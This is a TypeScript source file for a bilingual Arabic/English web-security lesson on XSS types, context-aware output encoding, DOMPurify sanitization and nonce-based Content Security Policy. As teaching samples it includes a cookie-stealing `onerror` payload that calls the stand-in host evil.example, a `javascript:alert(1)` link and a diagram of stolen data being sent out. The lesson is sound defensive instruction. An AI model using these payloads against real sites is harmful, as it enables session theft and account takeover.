import { t, p, ul, code, diagram, table, tip, warn, mistake, best, sec } from '../../helpers';
import type { Lesson } from '../../types';

const lesson: Lesson = {
  id: 'security-xss',
  title: t('الـ XSS: Cross-Site Scripting و Content Security Policy', 'XSS: Cross-Site Scripting and Content Security Policy'),
  summary: t(
    'أنواع الـ XSS (stored و reflected و DOM)، المهاجم يقدر يعمل إيه، الـ output encoding حسب السياق، حماية React و Angular و Blade والـ escape hatches بتاعتهم، الـ sanitization بـ DOMPurify، والـ CSP بـ nonces و Trusted Types.',
    'XSS types (stored, reflected, DOM), what attackers can do, context-aware output encoding, the protections in React, Angular and Blade and their escape hatches, sanitization with DOMPurify, and CSP with nonces and Trusted Types.',
  ),
  difficulty: 'intermediate',
  minutes: 20,
  group: t('ثغرات الويب', 'Web Vulnerabilities'),
  prerequisites: ['security-sessions-cookies'],
  objectives: [
    t('تفرق بين stored و reflected و DOM-based XSS', 'Distinguish stored, reflected and DOM-based XSS'),
    t('تفهم ليه الـ XSS بيكسر كل حماية تانية في الـ browser', 'Understand why XSS defeats every other browser protection'),
    t('تستخدم الـ framework auto-escaping صح وتعرف الـ sinks الخطيرة', 'Use framework auto-escaping correctly and know the dangerous sinks'),
    t('تعمل sanitize لـ HTML من اليوزر بـ DOMPurify', 'Sanitize user HTML with DOMPurify'),
    t('تكتب CSP strict بـ nonces', 'Write a strict nonce-based CSP'),
  ],
  sections: [
    sec('what', t('يعني إيه XSS؟', 'What is XSS?'), [
      p(
        "الـ XSS هو إن المهاجم ينجح يشغّل JavaScript بتاعه **جوه الـ origin بتاعك**. وده أسوأ من ما يبان: الكود ده بيشتغل بصلاحيات اليوزر بالظبط — يقرا أي حاجة في الصفحة، يبعت requests للـ API بالـ cookies بتاعته (فالـ CSRF tokens مش بتنفع)، يقرا الـ `localStorage` (بما فيها أي tokens)، يغير الـ form بتاع الـ password عشان يبعته لسيرفر المهاجم، أو يعرض login مزيف. يعني الـ XSS = **account takeover** في الغالب.",
        "XSS means an attacker manages to run their JavaScript **inside your origin**. That is worse than it sounds: the code runs with exactly the user's privileges — it reads anything on the page, sends API requests with their cookies (so CSRF tokens do not help), reads `localStorage` (including any tokens), rewrites the password form to post to the attacker, or shows a fake login. XSS usually equals **account takeover**.",
      ),
      table(
        [t('النوع', 'Type'), t('الـ payload بيعيش فين', 'Where the payload lives'), t('مثال', 'Example')],
        ['Stored', t('في الـ DB، وبيظهر لكل اللي يفتح الصفحة', 'In the DB, served to everyone viewing the page'), t('comment فيه `<img src=x onerror=...>`', 'A comment containing `<img src=x onerror=...>`')],
        ['Reflected', t('في الـ URL، والسيرفر بيرجعه في الـ HTML', 'In the URL, echoed by the server into HTML'), '`/search?q=<script>...</script>`'],
        ['DOM-based', t('الـ JS في الـ browser بياخد من `location` ويحط في sink', 'Client JS reads `location` and writes into a sink'), '`el.innerHTML = location.hash.slice(1)`'],
      ),
      diagram(`
        sequenceDiagram
          participant A as Attacker
          participant S as Your Server
          participant V as Victim Browser
          participant E as evil.example
          A->>S: POST comment with img onerror payload
          S->>S: store raw HTML in DB
          V->>S: GET /posts/42
          S->>V: HTML including the payload
          V->>V: payload runs in your origin
          V->>E: fetch evil.example with stolen data
          V->>S: POST /api/email change using victim session
      `, t('الـ Stored XSS: مرة واحدة يتخزن، ويضرب كل زائر.', 'Stored XSS: stored once, hits every visitor.')),
    ]),
    sec('encoding', t('الدفاع الأول: Output Encoding حسب السياق', 'Defence 1: context-aware output encoding'), [
      p(
        "القاعدة: **ماتعملش filter للـ input، اعمل encode للـ output حسب المكان اللي هيتحط فيه**. نفس النص `\"><script>` محتاج معاملة مختلفة جوه HTML text، جوه attribute، جوه URL، أو جوه JavaScript string.",
        "The rule: **do not filter input; encode output for the context it lands in**. The same text `\"><script>` needs different handling in HTML text, in an attribute, in a URL, or in a JavaScript string.",
      ),
      table(
        [t('السياق', 'Context'), t('المطلوب', 'Required'), t('ملاحظة', 'Note')],
        ['HTML body', t('`&` `<` `>` ← entities', '`&` `<` `>` → entities'), t('اللي الـ frameworks بتعمله أوتوماتيك', 'What frameworks do automatically')],
        ['HTML attribute', t('encode + attribute دايماً بين quotes', 'Encode + always quote attributes'), t('`onclick` و `style` خطر حتى مع encoding', '`onclick` and `style` are dangerous even when encoded')],
        ['URL (`href`, `src`)', t('اتأكد إن الـ scheme `http(s):` بس', 'Ensure the scheme is `http(s):` only'), t('`javascript:alert(1)` مفيهاش أي حرف محتاج escape!', '`javascript:alert(1)` contains no characters needing escaping!')],
        [t('JS جوه `<script>`', 'JS inside `<script>`'), t('ماتعملش كده؛ حط البيانات في `data-*` أو JSON script', 'Avoid; use `data-*` or a JSON script block'), t('`</script>` بيكسر الـ block', '`</script>` breaks out of the block')],
      ),
      code('tsx', `
        // React escapes text automatically
        <p>{comment.body}</p>                               // ✅ "<script>" shows as text

        // ❌ Sinks that bypass escaping
        <div dangerouslySetInnerHTML={{ __html: comment.body }} />
        <a href={user.website}>site</a>                     // javascript: URLs!

        // ✅ Validate URL schemes
        const safeUrl = (u: string) => {
          try { return ['http:', 'https:'].includes(new URL(u).protocol) ? u : '#'; } catch { return '#'; }
        };
        <a href={safeUrl(user.website)} rel="noopener noreferrer">site</a>
      `, {
        notes: [
          [5, 'الاسم نفسه بيحذرك. أي استخدام ليه لازم يعدي على sanitizer.', 'The name itself warns you. Every use must pass through a sanitizer.'],
          [6, 'React 19 بيعمل block لـ `javascript:` URLs، لكن الإصدارات الأقدم بتطلع warning بس — اعمل validation بنفسك.', 'React 19 blocks `javascript:` URLs, but older versions only warn — validate yourself.'],
        ],
      }),
      code('typescript', `
        // Angular sanitizes [innerHTML] automatically (strips <script>, on* handlers)
        // template: <div [innerHTML]="comment.body"></div>   ✅ sanitized

        // ❌ Disabling the sanitizer with user data
        this.html = this.sanitizer.bypassSecurityTrustHtml(comment.body);

        // ❌ Direct DOM access skips Angular entirely
        this.el.nativeElement.innerHTML = comment.body;
      `),
      code('blade', `
        {{ $comment->body }}          {{-- ✅ escaped with htmlspecialchars --}}
        {!! $comment->body !!}        {{-- ❌ raw output: only for trusted, sanitized HTML --}}
        <a href="{{ $user->website }}">   {{-- ⚠️ escaped, but javascript: still works: validate the scheme --}}
      `),
    ]),
    sec('dom-sanitize', t('الـ DOM sinks والـ Sanitization', 'DOM sinks and sanitization'), [
      ul(
        ["**Sinks خطيرة**: `innerHTML`، `outerHTML`، `insertAdjacentHTML`، `document.write`، `eval`، `new Function`، `setTimeout(string)`، `location = userInput`، jQuery `$(userInput)` و `.html()`.", "**Dangerous sinks**: `innerHTML`, `outerHTML`, `insertAdjacentHTML`, `document.write`, `eval`, `new Function`, `setTimeout(string)`, `location = userInput`, jQuery `$(userInput)` and `.html()`."],
        ["**Safe alternatives**: `textContent`، `setAttribute` للـ attributes العادية، `createElement`.", "**Safe alternatives**: `textContent`, `setAttribute` for ordinary attributes, `createElement`."],
        ["**Sources** اللي المهاجم بيتحكم فيها: `location.*`، `document.referrer`، `postMessage` data، `localStorage`، أي response من API.", "**Sources** the attacker controls: `location.*`, `document.referrer`, `postMessage` data, `localStorage`, any API response."],
      ),
      p(
        "لو محتاج فعلاً تعرض HTML من اليوزر (rich text editor، Markdown)، استخدم **DOMPurify** في الـ browser (أو مع `jsdom` على السيرفر). مابتكتبش regex بنفسك أبداً — الـ HTML parsing فيه آلاف الحالات الغريبة (mXSS).",
        "If you really must render user HTML (a rich text editor, Markdown), use **DOMPurify** in the browser (or with `jsdom` on the server). Never write your own regex — HTML parsing has thousands of odd cases (mXSS).",
      ),
      code('typescript', `
        import DOMPurify from 'dompurify';
        import { marked } from 'marked';

        const dirty = '<p>Hi</p><img src=x onerror="fetch(\\'//evil.example?c=\\'+document.cookie)"><a href="javascript:alert(1)">x</a>';
        const clean = DOMPurify.sanitize(dirty, {
          ALLOWED_TAGS: ['p', 'b', 'i', 'a', 'ul', 'ol', 'li', 'code', 'pre', 'img'],
          ALLOWED_ATTR: ['href', 'src', 'alt'],
        });
        console.log(clean);

        // Markdown → HTML → sanitize (marked does NOT sanitize by itself)
        const html = DOMPurify.sanitize(await marked.parse(userMarkdown));
      `, { output: '<p>Hi</p><img src="x"><a>x</a>' }),
      tip(
        "الـ Sanitize وقت العرض (output)، مش بس وقت الحفظ. لو حدّثت الـ sanitizer بعد ما ثغرة اتكشفت، البيانات القديمة تستفيد.",
        "Sanitize at render time (output), not only on save. If you upgrade the sanitizer after a bypass is found, old data benefits too.",
      ),
    ]),
    sec('csp', t('الدفاع التاني: Content Security Policy', 'Defence 2: Content Security Policy'), [
      p(
        "الـ CSP header بيقول للـ browser \"شغّل scripts بس من المصادر دي\". حتى لو حصل injection، الـ `<script>` المحقون مش هيشتغل لأنه مالوش الـ **nonce** الصح. ده defence in depth — مش بديل للـ encoding.",
        "The CSP header tells the browser \"only run scripts from these sources\". Even if injection happens, the injected `<script>` will not run because it lacks the correct **nonce**. This is defence in depth — not a substitute for encoding.",
      ),
      code('http', `
        Content-Security-Policy:
          script-src 'nonce-r4nd0mB64' 'strict-dynamic';
          object-src 'none';
          base-uri 'none';
          frame-ancestors 'self';
          report-to csp-endpoint
      `, {
        notes: [
          [2, 'nonce عشوائي جديد مع **كل response**، وكل `<script>` شرعي بياخد `nonce="r4nd0mB64"`. الـ `strict-dynamic` بيسمح للـ scripts دي تحمّل scripts تانية.', 'A fresh random nonce on **every response**; every legitimate `<script>` carries `nonce="r4nd0mB64"`. `strict-dynamic` lets those scripts load others.'],
          [5, '`frame-ancestors` بيمنع الـ clickjacking (بديل `X-Frame-Options`).', '`frame-ancestors` prevents clickjacking (replacing `X-Frame-Options`).'],
        ],
      }),
      code('typescript', `
        // Express: per-request nonce with helmet
        import helmet from 'helmet';
        import { randomBytes } from 'node:crypto';

        app.use((req, res, next) => { res.locals.nonce = randomBytes(16).toString('base64'); next(); });
        app.use(helmet({
          contentSecurityPolicy: {
            directives: {
              scriptSrc: [(req, res) => \`'nonce-\${res.locals.nonce}'\`, "'strict-dynamic'"],
              objectSrc: ["'none'"], baseUri: ["'none'"],
            },
          },
        }));
        // template: <script nonce="<%= nonce %>" src="/app.js"></script>
      `),
      warn(
        "`script-src 'unsafe-inline'` بيلغي فايدة الـ CSP ضد XSS تقريباً. ونشر CSP على domain فيه JSONP أو Angular قديم في allow-list ممكن يتعدّى. الـ nonce-based policy أقوى من allow-list للـ domains.",
        "`script-src 'unsafe-inline'` all but nullifies CSP against XSS. A domain allow-list that includes JSONP endpoints or old AngularJS can be bypassed. Nonce-based policies are stronger than domain allow-lists.",
      ),
      ul(
        ["ابدأ بـ `Content-Security-Policy-Report-Only` وراقب الـ reports قبل ما تعمل enforce.", "Start with `Content-Security-Policy-Report-Only` and watch reports before enforcing."],
        ["**Trusted Types** (`require-trusted-types-for 'script'`) بيخلي الـ browser يرفض أي string عادي في `innerHTML` — Angular بيدعمه built-in.", "**Trusted Types** (`require-trusted-types-for 'script'`) makes the browser reject plain strings in `innerHTML` — Angular supports it natively."],
        ["الـ `HttpOnly` cookies بتمنع سرقة الـ session cookie، لكن المهاجم لسه يقدر يبعت requests من جوه الصفحة. يعني بتقلل الضرر مش بتمنعه.", "`HttpOnly` cookies stop session-cookie theft, but the attacker can still send requests from within the page. They reduce damage, not prevent it."],
      ),
      mistake(
        "تحط الـ JWT في `localStorage` وتقول \"احنا React فمفيش XSS\". dependency واحدة compromised في npm أو `dangerouslySetInnerHTML` واحد كفاية.",
        "Putting the JWT in `localStorage` and saying \"we use React, so no XSS\". One compromised npm dependency or a single `dangerouslySetInnerHTML` is enough.",
      ),
      best(
        "الطبقات: framework auto-escaping + ممنوع raw HTML إلا عبر DOMPurify + URL scheme validation + strict CSP بـ nonces + HttpOnly cookies + `X-Content-Type-Options: nosniff` + lint rules (`react/no-danger`).",
        "Layers: framework auto-escaping + no raw HTML except via DOMPurify + URL scheme validation + strict nonce CSP + HttpOnly cookies + `X-Content-Type-Options: nosniff` + lint rules (`react/no-danger`).",
      ),
    ]),
  ],
  quiz: [
    {
      q: t('في React، `<a href={user.url}>` ممكن يبقى XSS لو...', 'In React, `<a href={user.url}>` can be XSS if...'),
      options: [t('الـ url فيه `<`', 'The url contains `<`'), t('الـ url بيبدأ بـ `javascript:`', 'The url starts with `javascript:`'), t('الـ url طويل', 'The url is long'), t('مستحيل في React', 'Impossible in React')],
      answer: 1,
      explanation: t('الـ escaping مش بيغير الـ scheme؛ لازم validation.', 'Escaping does not change the scheme; validation is needed.'),
      difficulty: 'intermediate',
    },
    {
      q: t('`el.innerHTML = location.hash.slice(1)` نوعه إيه؟', '`el.innerHTML = location.hash.slice(1)` is which type?'),
      options: ['Stored XSS', 'Reflected XSS', 'DOM-based XSS', 'CSRF'],
      answer: 2,
      explanation: t('الـ source والـ sink الاتنين في الـ browser، والسيرفر مابيشوفش الـ hash أصلاً.', 'Both source and sink are in the browser; the server never sees the hash.'),
      difficulty: 'intermediate',
    },
    {
      q: t('ليه الـ CSRF token مابيحميش من XSS؟', 'Why does a CSRF token not protect against XSS?'),
      options: [
        t('لأنه بيتسرب في الـ URL', 'It leaks in the URL'),
        t('لأن الـ script المحقون في نفس الـ origin ويقدر يقرا الـ token ويبعته', 'Injected script runs in the same origin and can read and send the token'),
        t('لأنه random', 'Because it is random'),
        t('بيحمي فعلاً', 'It does protect'),
      ],
      answer: 1,
      explanation: t('الـ XSS بيكسر الـ same-origin assumptions كلها.', 'XSS breaks every same-origin assumption.'),
      difficulty: 'advanced',
    },
    {
      q: t('أقوى شكل للـ CSP ضد XSS؟', 'The strongest CSP form against XSS?'),
      options: [t("`'unsafe-inline'`", "`'unsafe-inline'`"), t('allow-list بـ CDNs', 'An allow-list of CDNs'), t("nonce لكل response + `'strict-dynamic'`", "A per-response nonce + `'strict-dynamic'`"), t('`default-src *`', '`default-src *`')],
      answer: 2,
      explanation: t('المهاجم مايقدرش يخمن nonce عشوائي جديد.', 'An attacker cannot guess a fresh random nonce.'),
      difficulty: 'advanced',
    },
  ],
  exercises: [
    {
      title: t('Comment component آمن بـ Markdown', 'A safe Markdown comment component'),
      difficulty: 'intermediate',
      requirements: [
        t('React component بياخد `markdown` ويعرضه كـ HTML.', 'A React component that takes `markdown` and renders HTML.'),
        t('اسمح بـ links بس `https:`، وضيف `rel="noopener noreferrer"` و `target="_blank"`.', 'Allow only `https:` links, adding `rel="noopener noreferrer"` and `target="_blank"`.'),
        t('مفيش images ولا iframes.', 'No images or iframes.'),
      ],
      hints: [t('DOMPurify عنده hook اسمه `afterSanitizeAttributes`.', 'DOMPurify has an `afterSanitizeAttributes` hook.')],
      solution: {
        lang: 'tsx',
        code: `import DOMPurify from 'dompurify';
import { marked } from 'marked';
import { useMemo } from 'react';

DOMPurify.addHook('afterSanitizeAttributes', (node) => {
  if (node.tagName === 'A') {
    const href = node.getAttribute('href') ?? '';
    if (!href.startsWith('https://')) node.removeAttribute('href');
    node.setAttribute('target', '_blank');
    node.setAttribute('rel', 'noopener noreferrer');
  }
});

export function Comment({ markdown }: { markdown: string }) {
  const html = useMemo(() => DOMPurify.sanitize(marked.parse(markdown, { async: false }) as string, {
    ALLOWED_TAGS: ['p', 'a', 'strong', 'em', 'code', 'pre', 'ul', 'ol', 'li', 'blockquote'],
    ALLOWED_ATTR: ['href', 'target', 'rel'],
  }), [markdown]);
  return <div className="comment" dangerouslySetInnerHTML={{ __html: html }} />;
}`,
      },
      explanation: t('الـ `dangerouslySetInnerHTML` مقبول هنا بس لأن المدخل عدّى على sanitizer بـ allow-list ضيقة.', '`dangerouslySetInnerHTML` is acceptable here only because the input passed a sanitizer with a tight allow-list.'),
    },
  ],
  interview: [
    {
      q: t('React بيحميك من XSS؟', 'Does React protect you from XSS?'),
      a: t(
        "بيعمل escape لأي `{value}` في الـ text والـ attributes، وده بيقفل أغلب الحالات. لكن مش بيحميك من: `dangerouslySetInnerHTML`، `javascript:` URLs في `href` (React 19 بيمنعها)، الـ refs مع `innerHTML`، SSR بيحط state في `<script>` من غير serialization آمن، والـ dependencies الخبيثة. فالـ CSP و HttpOnly cookies لسه مطلوبين.",
        "It escapes every `{value}` in text and attributes, which closes most cases. It does not protect against: `dangerouslySetInnerHTML`, `javascript:` URLs in `href` (React 19 blocks them), refs with `innerHTML`, SSR embedding state in `<script>` without safe serialization, and malicious dependencies. CSP and HttpOnly cookies are still needed.",
      ),
      level: 'mid',
      kind: 'concept',
    },
    {
      q: t('لقيت stored XSS في production. هتعمل إيه؟', 'You find stored XSS in production. What do you do?'),
      a: t(
        "(1) Fix فوري: encode/sanitize في الـ output، deploy. (2) نظف البيانات المتخزنة أو اعمل sanitize ليها. (3) فعّل CSP report-only لو مش موجود عشان تشوف لو في exploitation. (4) راجع الـ logs: مين شاف الصفحات المصابة، وهل في requests غريبة؟ (5) لو احتمال سرقة sessions: اعمل revoke للـ sessions والـ tokens. (6) post-mortem + lint rule + test يمنع الرجوع.",
        "(1) Immediate fix: encode/sanitize at output, deploy. (2) Clean or sanitize stored data. (3) Enable CSP report-only if absent to detect exploitation. (4) Review logs: who viewed affected pages, any odd requests? (5) If sessions may be stolen: revoke sessions and tokens. (6) Post-mortem + lint rule + regression test.",
      ),
      level: 'advanced',
      kind: 'scenario',
    },
  ],
  related: ['security-csrf-cors', 'security-sessions-cookies', 'security-jwt', 'security-owasp-top10', 'react', 'angular'],
  realWorld: [
    t('دودة Samy على MySpace (2005) انتشرت لمليون profile في 20 ساعة بـ stored XSS.', 'The Samy worm on MySpace (2005) spread to a million profiles in 20 hours via stored XSS.'),
    t('British Airways (2018): script متعدل سرق بيانات 380,000 كارت من صفحة الدفع — نفس فكرة الـ injected JS.', 'British Airways (2018): a tampered script skimmed 380,000 cards from the payment page — the same injected-JS idea.'),
    t('Google بتطبق CSP بـ nonces و Trusted Types على أغلب منتجاتها.', 'Google enforces nonce-based CSP and Trusted Types across most of its products.'),
  ],
};
export default lesson;
